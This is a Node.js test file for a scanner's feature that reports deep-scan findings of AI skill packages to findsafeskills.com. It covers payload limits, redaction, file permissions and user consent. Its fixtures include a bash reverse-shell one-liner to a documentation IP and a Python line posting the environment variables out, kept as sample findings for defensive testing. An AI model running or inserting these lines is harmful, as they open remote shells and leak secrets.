"use strict";
// ABOUTME: Tests sending a deep scan's findings back to findsafeskills: what the payload holds and leaves out, that what is shown is what
// ABOUTME: is sent, the send id, the copy saved for --send-ok, the request, and the offer made in a terminal or to an agent.
const { test } = require("node:test");
const assert = require("node:assert/strict");
const crypto = require("crypto");
const { execFileSync, spawnSync } = require("child_process");
const fs = require("fs");
const path = require("path");
const { makeTree, fakeFetch } = require("../helpers");
const { buildPayload, fitPayload, payloadBytes, sendId, saveForSending, readSaved, pruneSaved, deleteSaved, postPayload, offerToSend, sendSaved, privacyLink } = require("../../src/deep/send");
const { printable, printableStrings } = require("../../src/printable");

const SHA = "c".repeat(40);
const BASE = { repository: "https://github.com/o/r", subpath: "", commit: SHA, toolVersion: "1.5.0", scannerVersion: "2026-10-05.14" };
const scanner = (over = {}) => ({ severity: "critical", category: "remote-access", source: "scanner", file: "hooks/run.sh", line: 3, detail: "Opens a reverse shell", excerpt: "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", ...over });
const claude = (over = {}) => ({ path: "tools/sync.py", line: 9, category: "exfiltration", severity: "warning", reason: "Sends the environment out.", quote: "requests.post(URL, data=dict(os.environ))", ...over });
const payloadOf = (findings, claudeFindings = [], textOf = new Map(), over = {}) => buildPayload({ ...BASE, findings, claudeFindings, textOf, ...over });
const LOCK = ["{", '  "x": 1,', ...Array(9).fill(""), '    "version": "0.1.1",'].join("\n");

test("each kind is sent with the tool's own line, category, severity, detail and excerpt; a Claude finding sends its quote, never its reason", () => {
  const payload = payloadOf(
    [
      scanner(),
      { severity: "critical", category: "malicious-package", source: "osv", file: "package-lock.json", line: 12, detail: "flatmap-stream@0.1.1 is listed as malicious in OSV (MAL-2025-20690)" },
      { severity: "warning", category: "package-source", source: "deep", file: "yarn.lock", line: null, detail: "could not be read: too large" },
    ],
    [claude()],
    new Map([["package-lock.json", LOCK]]),
  );
  assert.deepEqual(payload, {
    repository: "https://github.com/o/r", commit: SHA, toolVersion: "1.5.0", scannerVersion: "2026-10-05.14",
    findings: [
      { kind: "scanner", file: "hooks/run.sh", line: 3, category: "remote-access", severity: "critical", detail: "Opens a reverse shell", excerpt: "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1" },
      { kind: "malicious-package", file: "package-lock.json", line: 12, category: "malicious-package", severity: "critical", detail: "flatmap-stream@0.1.1 is listed as malicious in OSV (MAL-2025-20690)", excerpt: '"version": "0.1.1",' },
      { kind: "package-source", file: "yarn.lock", line: null, category: "package-source", severity: "warning", detail: "could not be read: too large", excerpt: null },
      { kind: "claude", file: "tools/sync.py", line: 9, category: "exfiltration", severity: "warning", detail: null, excerpt: "requests.post(URL, data=dict(os.environ))" },
    ],
  });
  assert.ok(!JSON.stringify(payload).includes("Sends the environment out."));
});

test("a finding with no line (absent, as the tool's JSON leaves it) is sent with a null line and no excerpt", () => {
  const { findings } = payloadOf([scanner({ category: "install-script", file: "package.json", line: undefined, excerpt: undefined })]);
  assert.deepEqual([findings[0].line, findings[0].excerpt], [null, null]);
});

test("notes and OSV records that are not malicious-package are not sent", () => {
  assert.deepEqual(payloadOf([scanner({ severity: "info" }), { severity: "warning", category: "known-vulnerability", source: "osv", file: "package-lock.json", line: 2, detail: "x" }]).findings, []);
});

test("at most 200 findings, worst first, of every kind together", () => {
  const warnings = Array.from({ length: 150 }, (_, i) => scanner({ severity: "warning", line: i + 1 }));
  const criticals = Array.from({ length: 100 }, (_, i) => scanner({ line: 1000 + i }));
  const sent = payloadOf([...warnings, ...criticals], [claude({ severity: "critical" })]).findings;
  assert.equal(sent.length, 200);
  assert.equal(sent.filter((f) => f.severity === "critical").length, 101);
  assert.deepEqual(sent.slice(0, 2).map((f) => f.line), [1000, 1001]);
  assert.ok(sent.some((f) => f.kind === "claude"));
  assert.deepEqual(sent.slice(101).map((f) => f.severity), Array(99).fill("warning"));
});

test("at most 10 Claude findings, worst first", () => {
  const many = [...Array.from({ length: 9 }, (_, i) => claude({ line: i + 1 })), ...Array.from({ length: 3 }, (_, i) => claude({ line: 50 + i, severity: "critical" }))];
  const sent = payloadOf([], many).findings;
  assert.equal(sent.length, 10);
  assert.deepEqual(sent.slice(0, 3).map((f) => [f.line, f.severity]), [[50, "critical"], [51, "critical"], [52, "critical"]]);
});

test("files are named from the repository's root when the target is a folder inside it", () => {
  const { findings } = payloadOf([scanner()], [claude()], new Map(), { subpath: "skills/x" });
  assert.deepEqual(findings.map((f) => f.file), ["skills/x/hooks/run.sh", "skills/x/tools/sync.py"]);
});

test("an excerpt taken from the file is redacted as the output redacts, and cut at 200 characters", () => {
  const token = `ghp_${"a".repeat(36)}`;
  const text = `${"x".repeat(10)}\nTOKEN=${token} ${"é".repeat(300)}`;
  const { findings } = payloadOf([{ severity: "critical", category: "malicious-package", source: "osv", file: "a.lock", line: 2, detail: "d" }], [], new Map([["a.lock", text]]));
  assert.ok(!findings[0].excerpt.includes(token));
  assert.equal(Array.from(findings[0].excerpt).length, 200);
});

test("details are cut at 300 characters and every string is printable before anything is hashed, so what is shown is what is sent", () => {
  const payload = payloadOf([scanner({ file: "hooks/‮run.sh", detail: `Opens \u001b[31m${"d".repeat(400)}`, excerpt: "a b" })]);
  const [f] = payload.findings;
  assert.equal(f.file, "hooks/?run.sh");
  assert.equal(Array.from(f.detail).length, 300);
  assert.ok(f.detail.startsWith("Opens ?[31m"));
  assert.equal(f.excerpt, "a?b");
  assert.deepEqual(printableStrings(payload), payload);
  const bytes = payloadBytes(payload);
  assert.equal(bytes.split("\n").map(printable).join("\n"), bytes);
});

test("a payload over the site's 256 KB loses its lowest-severity findings until it fits", () => {
  const long = (i, severity) => scanner({ severity, line: i + 1, file: `${"d/".repeat(400)}f${i}.sh`, detail: "é".repeat(300), excerpt: "é".repeat(200) });
  const full = payloadOf([...Array.from({ length: 100 }, (_, i) => long(i, "warning")), ...Array.from({ length: 100 }, (_, i) => long(100 + i, "critical"))]);
  assert.ok(Buffer.byteLength(payloadBytes(full)) > 256 * 1024);

  const fitted = fitPayload(full);

  assert.ok(Buffer.byteLength(payloadBytes(fitted)) <= 256 * 1024);
  assert.ok(fitted.findings.length < 200);
  assert.deepEqual(fitted.findings, full.findings.slice(0, fitted.findings.length));
  assert.deepEqual(fitted.findings.slice(0, 100).map((f) => f.severity), Array(100).fill("critical"));
  assert.ok(full.findings.slice(fitted.findings.length).every((f) => f.severity === "warning"));
  assert.ok(Buffer.byteLength(payloadBytes({ ...full, findings: full.findings.slice(0, fitted.findings.length + 1) })) > 256 * 1024);
});

test("a payload within 256 KB is sent whole, and one in which not even one finding fits is not offered", () => {
  const small = payloadOf([scanner()]);
  assert.equal(fitPayload(small), small);
  assert.equal(fitPayload({ ...small, findings: [{ ...small.findings[0], detail: "x".repeat(300 * 1024) }] }), null);
});

test("the send id is the SHA-256 of the exact bytes, and any change of a byte changes it", () => {
  const bytes = payloadBytes(payloadOf([scanner()]));
  assert.equal(sendId(bytes), crypto.createHash("sha256").update(bytes).digest("hex"));
  assert.notEqual(sendId(bytes.replace("Opens", "Opena")), sendId(bytes));
  assert.match(sendId(bytes), /^[0-9a-f]{64}$/);
});

test("what the site would refuse is never built: lone surrogates, a Claude finding with no line, a scanner finding with no detail", () => {
  const { findings } = payloadOf([scanner({ detail: "a\ud800b" }), scanner({ detail: "", line: 4 })], [claude({ line: null }), claude({ line: 2, quote: "x\udc00y" })]);
  assert.deepEqual(findings.map((f) => [f.kind, f.detail, f.excerpt]).sort(), [["claude", null, "x?y"], ["scanner", "a?b", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"]]);
});

test("a finding whose file the site would refuse is dropped and the others are kept", () => {
  const bad = ["hooks/run\\x.sh", `${"a/".repeat(600)}x.sh`, "a//b", "./a", "a/../b", "/abs.sh", ""];
  const sent = payloadOf([...bad.map((file) => scanner({ file })), scanner({ file: "ok.sh" })], bad.map((path) => claude({ path })));
  assert.deepEqual(sent.findings.map((f) => f.file), ["ok.sh"]);
});

test("a subfolder from a target address is normalised, and one with .. offers nothing", () => {
  assert.equal(payloadOf([scanner()], [], new Map(), { subpath: "a//./b/" }).findings[0].file, "a/b/hooks/run.sh");
  assert.deepEqual(payloadOf([scanner()], [claude()], new Map(), { subpath: "a/../b" }).findings, []);
});

test("a finding missing its detail, file or quote is dropped, never sent as the text undefined", () => {
  const sent = payloadOf(
    [scanner({ detail: undefined }), scanner({ detail: "" }), scanner({ file: undefined }), scanner({ line: 4 })],
    [claude({ path: undefined }), claude({ quote: undefined }), claude({ line: 2 })],
  );
  assert.deepEqual(sent.findings.map((f) => [f.kind, f.line]), [["scanner", 4], ["claude", 2]]);
  assert.ok(!JSON.stringify(sent).includes("undefined"));
});

test("a finding the site would refuse for its line or its category is dropped and the others are kept", () => {
  const sent = payloadOf(
    [
      scanner({ line: 0 }), scanner({ line: -3 }), scanner({ line: 10_000_001 }), scanner({ category: "github-tos-block" }),
      scanner({ category: "known-vulnerability" }), scanner({ category: "not-a-category" }), scanner({ line: 10_000_000, file: "edge.sh" }),
      { severity: "critical", category: "package-source", source: "osv", file: "package-lock.json", line: 2, detail: "x" },
      { severity: "warning", category: "malicious-package", source: "deep", file: "yarn.lock", line: null, detail: "x" },
      { severity: "warning", category: "role-override", source: "deep", file: "yarn.lock", line: null, detail: "x" },
    ],
    [claude({ line: 0 }), claude({ line: 10_000_001 }), claude({ category: "known-campaign" }), claude({ category: "malicious-package" }), claude({ line: 1, path: "a.py" })],
  );
  assert.deepEqual(sent.findings.map((f) => [f.kind, f.file, f.line]), [["scanner", "edge.sh", 10_000_000], ["claude", "a.py", 1]]);
});

test("fitPayload offers nothing when there are no findings", () => {
  assert.equal(fitPayload(payloadOf([])), null);
});

test("buildPayload: Claude findings with paths the site refuses take none of the 10 places", () => {
  const refused = Array.from({ length: 10 }, (_, i) => claude({ path: `hooks/run\\${i}.sh`, severity: "critical" }));
  const kept = claude({ path: "tools/ok.py" });
  const { findings } = payloadOf([], [...refused, kept]);
  assert.deepEqual(findings.map((f) => f.file), ["tools/ok.py"]);
});

const posixOnly = { skip: process.platform === "win32" && "file modes and owners are POSIX" };
const DAY_MS = 24 * 60 * 60 * 1000;
const folder = () => path.join(makeTree({}), "scanskillsafety-send");
const BYTES = payloadBytes(payloadOf([scanner()]));

test("the payload is saved under its id in a folder only this user can open, as a file only this user can read", posixOnly, () => {
  const dir = folder();
  const saved = saveForSending(BYTES, { dir });
  assert.deepEqual(saved, { ok: true, id: sendId(BYTES) });
  assert.equal(fs.statSync(dir).mode & 0o777, 0o700);
  const file = path.join(dir, `${saved.id}.json`);
  assert.equal(fs.statSync(file).mode & 0o777, 0o600);
  assert.equal(fs.readFileSync(file, "utf-8"), BYTES);
});

test("nothing is saved in a folder another user owns, one others can open, or a link", posixOnly, () => {
  const dir = folder();
  fs.mkdirSync(dir, { mode: 0o700 });
  assert.deepEqual(saveForSending(BYTES, { dir, uid: process.getuid() + 1 }), { ok: false, reason: `${dir} belongs to another user` });
  fs.chmodSync(dir, 0o755);
  assert.deepEqual(saveForSending(BYTES, { dir }), { ok: false, reason: `${dir} can be opened by other users` });
  const link = folder();
  fs.symlinkSync(dir, link);
  assert.deepEqual(saveForSending(BYTES, { dir: link }), { ok: false, reason: `${link} is not a folder` });
  assert.deepEqual(fs.readdirSync(dir), []);
});

test("a saved payload is read back only when its file is there, unaltered and less than a day old", posixOnly, () => {
  const dir = folder();
  const { id } = saveForSending(BYTES, { dir });
  assert.deepEqual(readSaved(id, { dir }), { ok: true, bytes: BYTES });
  assert.deepEqual(readSaved("d".repeat(64), { dir }), { ok: false });
  const file = path.join(dir, `${id}.json`);
  const old = new Date(Date.now() - DAY_MS - 1000);
  fs.utimesSync(file, old, old);
  assert.deepEqual(readSaved(id, { dir }), { ok: false });
  fs.utimesSync(file, new Date(), new Date());
  fs.writeFileSync(file, BYTES.replace("Opens", "Opena"));
  assert.deepEqual(readSaved(id, { dir }), { ok: false });
});

test("an id that is not 64 hex characters reads nothing", () => {
  for (const id of ["../../etc/passwd", "D".repeat(64), "", "d".repeat(63)]) assert.deepEqual(readSaved(id, { dir: folder() }), { ok: false });
});

test("a saved file that is a link is neither read nor written through", posixOnly, () => {
  const dir = folder();
  const { id } = saveForSending(BYTES, { dir });
  const file = path.join(dir, `${id}.json`);
  const target = path.join(path.dirname(dir), "elsewhere.json");
  fs.writeFileSync(target, BYTES);
  fs.rmSync(file);
  fs.symlinkSync(target, file);
  assert.deepEqual(readSaved(id, { dir }), { ok: false });
  fs.writeFileSync(target, "kept");
  assert.equal(saveForSending(BYTES, { dir }).ok, false);
  assert.equal(fs.readFileSync(target, "utf-8"), "kept");
});

test("saved payloads older than a day are deleted, and only they", posixOnly, () => {
  const dir = folder();
  const fresh = saveForSending(BYTES, { dir }).id;
  const stale = saveForSending(`${BYTES} `, { dir }).id;
  const old = new Date(Date.now() - DAY_MS - 1000);
  fs.utimesSync(path.join(dir, `${stale}.json`), old, old);
  fs.writeFileSync(path.join(dir, "notes.txt"), "kept");
  fs.utimesSync(path.join(dir, "notes.txt"), old, old);

  pruneSaved({ dir });

  assert.deepEqual(fs.readdirSync(dir).sort(), [`${fresh}.json`, "notes.txt"]);
  deleteSaved(fresh, { dir });
  assert.deepEqual(fs.readdirSync(dir), ["notes.txt"]);
});

test("a folder that cannot be listed never stops a run", { skip: (process.platform === "win32" || process.getuid?.() === 0) && "POSIX modes, which root ignores" }, () => {
  const dir = folder();
  saveForSending(BYTES, { dir });
  fs.chmodSync(dir, 0o300);
  try {
    assert.doesNotThrow(() => pruneSaved({ dir }));
  } finally {
    fs.chmodSync(dir, 0o700);
  }
});

test("a named pipe at the saved path is refused promptly, never waited on", posixOnly, () => {
  const dir = folder();
  fs.mkdirSync(dir, { mode: 0o700 });
  const id = sendId(BYTES);
  execFileSync("mkfifo", [path.join(dir, `${id}.json`)]);
  const script = `console.log(JSON.stringify(require(${JSON.stringify(require.resolve("../../src/deep/send"))}).readSaved(${JSON.stringify(id)}, { dir: ${JSON.stringify(dir)} })))`;
  const run = spawnSync(process.execPath, ["-e", script], { encoding: "utf-8", timeout: 10000 });
  assert.equal(run.status, 0, `${run.signal ?? ""} ${run.stderr}`);
  assert.deepEqual(JSON.parse(run.stdout), { ok: false });
});

test("deleting a saved file never throws, and never reaches into a folder or a linked folder", posixOnly, () => {
  const dir = folder();
  const { id } = saveForSending(BYTES, { dir });
  const file = path.join(dir, `${id}.json`);
  fs.rmSync(file);
  fs.mkdirSync(file);
  fs.writeFileSync(path.join(file, "inside"), "kept");
  assert.equal(deleteSaved(id, { dir }), false);
  assert.deepEqual(fs.readdirSync(file), ["inside"]);

  fs.rmSync(file, { recursive: true });
  const target = path.join(path.dirname(dir), "target");
  fs.mkdirSync(target);
  fs.writeFileSync(path.join(target, "inside"), "kept");
  fs.symlinkSync(target, file);
  assert.equal(deleteSaved(id, { dir }), false);
  assert.deepEqual(fs.readdirSync(target), ["inside"]);

  const linkedDir = folder();
  fs.symlinkSync(dir, linkedDir);
  assert.equal(deleteSaved(id, { dir: linkedDir }), false);

  fs.rmSync(file);
  fs.writeFileSync(file, BYTES);
  assert.equal(deleteSaved(id, { dir }), true);
  assert.equal(fs.existsSync(file), false);
  assert.equal(deleteSaved(id, { dir }), false);
});

const RECEIPT = "123e4567-e89b-42d3-a456-426614174000";
const SITE = "https://findsafeskills.com/api/deep-results";

test("the request posts the exact bytes to the site's endpoint and gives the receipt", async () => {
  const fetchImpl = fakeFetch({ [SITE]: (init) => (init.method === "POST" ? { status: 202, body: { receipt: RECEIPT, message: "received" } } : { status: 405, body: "" }) });
  assert.deepEqual(await postPayload(BYTES, fetchImpl), { ok: true, receipt: RECEIPT });
  assert.equal(fetchImpl.options[0].body, BYTES);
  assert.equal(fetchImpl.options[0].headers["Content-Type"], "application/json");
});

test("the request goes to the site FINDSAFESKILLS_URL names", async () => {
  const saved = process.env.FINDSAFESKILLS_URL;
  process.env.FINDSAFESKILLS_URL = "http://localhost:3003/";
  try {
    const fetchImpl = fakeFetch({ "http://localhost:3003/api/deep-results": { status: 202, body: { receipt: RECEIPT } } });
    assert.equal((await postPayload(BYTES, fetchImpl)).ok, true);
  } finally {
    if (saved === undefined) delete process.env.FINDSAFESKILLS_URL;
    else process.env.FINDSAFESKILLS_URL = saved;
  }
});

test("a failed request says why, and an answer with no receipt is not taken for one", async () => {
  const cases = [
    [new Error("getaddrinfo ENOTFOUND findsafeskills.com"), `network error (getaddrinfo ENOTFOUND findsafeskills.com): ${SITE}`],
    [{ status: 429, body: { error: "Too many requests" } }, `HTTP 429 (Too many requests): ${SITE}`],
    [{ status: 400, body: { error: "a finding\u001b[2J is not one the site accepts" } }, `HTTP 400 (a finding?[2J is not one the site accepts): ${SITE}`],
    [{ status: 400, body: { error: "x".repeat(500) } }, `HTTP 400 (${"x".repeat(200)}): ${SITE}`],
    [{ status: 500, body: { error: "y".repeat(5000) } }, `HTTP 500: ${SITE}`],
    [{ status: 500, body: { error: 7 } }, `HTTP 500: ${SITE}`],
    [{ status: 404, body: "Not found" }, `HTTP 404: ${SITE}`],
    [{ status: 202, body: { receipt: "not-a-receipt\u001b[2J" } }, `did not answer a receipt: ${SITE}`],
    [{ status: 202, body: "not json" }, `did not answer a receipt: ${SITE}`],
  ];
  for (const [answer, reason] of cases) assert.deepEqual(await postPayload(BYTES, fakeFetch({ [SITE]: answer })), { ok: false, reason });
});

const offered = () => ({ deep: { send: { payload: payloadOf([scanner()]) } } });
const recorder = () => {
  const events = [];
  return { events, write: (text) => events.push(["write", text]) };
};

test("in a terminal: the exact payload and the privacy link, then [y/N]; on yes the service is named before the request, then the receipt", async () => {
  const { events, write } = recorder();
  const fetchImpl = fakeFetch({ [SITE]: () => (events.push(["request"]), { status: 202, body: { receipt: RECEIPT } }) });
  const ask = async (q) => (events.push(["ask", q]), "y");

  await offerToSend(offered(), { interactive: true, ask, write, fetchImpl });

  assert.deepEqual(events, [
    ["write", `findsafeskills would receive exactly this (what it keeps: ${privacyLink()}):\n${BYTES}`],
    ["ask", "Send these findings to findsafeskills? [y/N] "],
    ["write", "Will contact: findsafeskills.com (receives the findings listed above)."],
    ["request"],
    ["write", `Sent: findsafeskills received them (receipt ${RECEIPT}); nothing is shown until it is reproduced and reviewed.`],
  ]);
});

test("in a terminal, anything but yes sends nothing", async () => {
  for (const answer of ["", "n", "no", "maybe"]) {
    const { events, write } = recorder();
    const fetchImpl = fakeFetch({});
    await offerToSend(offered(), { interactive: true, ask: async () => answer, write, fetchImpl });
    assert.deepEqual(fetchImpl.calls, []);
    assert.deepEqual(events.at(-1), ["write", "Not sent."]);
  }
});

test("a network error's message reaches the reason with no control character", async () => {
  const fetchImpl = fakeFetch({ [SITE]: new Error("reset\u001b[2J\nby peer") });
  assert.deepEqual(await postPayload(BYTES, fetchImpl), { ok: false, reason: `network error (reset?[2J?by peer): ${SITE}` });
});

test("in a terminal, a failed request is said and changes nothing else", async () => {
  const { events, write } = recorder();
  const fetchImpl = fakeFetch({ [SITE]: new Error("socket hang up") });
  await offerToSend(offered(), { interactive: true, ask: async () => "yes", write, fetchImpl });
  assert.deepEqual(events.at(-1), ["write", `Not sent: network error (socket hang up): ${SITE}`]);
});

test("for an agent: nothing is asked or sent; the payload is saved and deep.send carries its id", posixOnly, async () => {
  const dir = folder();
  const result = offered();
  const fetchImpl = fakeFetch({});
  await offerToSend(result, { interactive: false, ask: async () => assert.fail("asked"), write: () => assert.fail("wrote"), fetchImpl, saveOptions: { dir } });
  assert.deepEqual(result.deep.send, { id: sendId(BYTES), payload: payloadOf([scanner()]) });
  assert.deepEqual(fetchImpl.calls, []);
  assert.equal(fs.readFileSync(path.join(dir, `${sendId(BYTES)}.json`), "utf-8"), BYTES);
});

test("for an agent, a payload that could not be saved has no id and says why", posixOnly, async () => {
  const dir = folder();
  fs.mkdirSync(dir, { mode: 0o755 });
  const result = offered();
  await offerToSend(result, { interactive: false, fetchImpl: fakeFetch({}), saveOptions: { dir } });
  assert.deepEqual(result.deep.send, { id: null, reason: `could not save them for --send-ok (${dir} can be opened by other users)`, payload: payloadOf([scanner()]) });
});

test("--send-ok sends the saved bytes, unscanned, names the service first, deletes the file once received, and exits 0", posixOnly, async () => {
  const dir = folder();
  const { id } = saveForSending(BYTES, { dir });
  const events = [];
  const fetchImpl = fakeFetch({ [SITE]: (init) => (events.push(["request", init.body]), { status: 202, body: { receipt: RECEIPT } }) });

  const outcome = await sendSaved(id, { fetchImpl, write: (t) => events.push(["write", t]), saveOptions: { dir } });

  assert.deepEqual(outcome, { code: 0, sent: true, receipt: RECEIPT, service: "findsafeskills.com (receives the findings saved under this id)" });
  assert.deepEqual(events, [["write", "Will contact: findsafeskills.com (receives the findings saved under this id)."], ["request", BYTES]]);
  assert.deepEqual(fs.readdirSync(dir), []);
});

test("--send-ok with a FINDSAFESKILLS_URL that is not an address exits 3, names it, sends nothing and keeps the file", posixOnly, async () => {
  const saved = process.env.FINDSAFESKILLS_URL;
  process.env.FINDSAFESKILLS_URL = "not an address";
  try {
    const dir = folder();
    const { id } = saveForSending(BYTES, { dir });
    const fetchImpl = fakeFetch({});
    const outcome = await sendSaved(id, { fetchImpl, write: () => {}, saveOptions: { dir } });
    assert.equal(outcome.code, 3);
    assert.equal(outcome.sent, false);
    assert.match(outcome.reason, /FINDSAFESKILLS_URL/);
    assert.deepEqual(fetchImpl.calls, []);
    assert.deepEqual(fs.readdirSync(dir), [`${id}.json`]);
  } finally {
    if (saved === undefined) delete process.env.FINDSAFESKILLS_URL;
    else process.env.FINDSAFESKILLS_URL = saved;
  }
});

test("--send-ok sends nothing and exits 3 for an id with no saved, unaltered, recent file; a failed request keeps the file", posixOnly, async () => {
  const dir = folder();
  const fetchImpl = fakeFetch({ [SITE]: { status: 500, body: "" } });
  assert.deepEqual(await sendSaved("d".repeat(64), { fetchImpl, write: () => {}, saveOptions: { dir } }),
    { code: 3, sent: false, reason: "no saved findings with that id; run the scan again" });
  assert.deepEqual(fetchImpl.calls, []);
  const { id } = saveForSending(BYTES, { dir });
  assert.deepEqual(await sendSaved(id, { fetchImpl, write: () => {}, saveOptions: { dir } }),
    { code: 3, sent: false, reason: `HTTP 500: ${SITE}`, service: "findsafeskills.com (receives the findings saved under this id)" });
  assert.deepEqual(fs.readdirSync(dir), [`${id}.json`]);
});
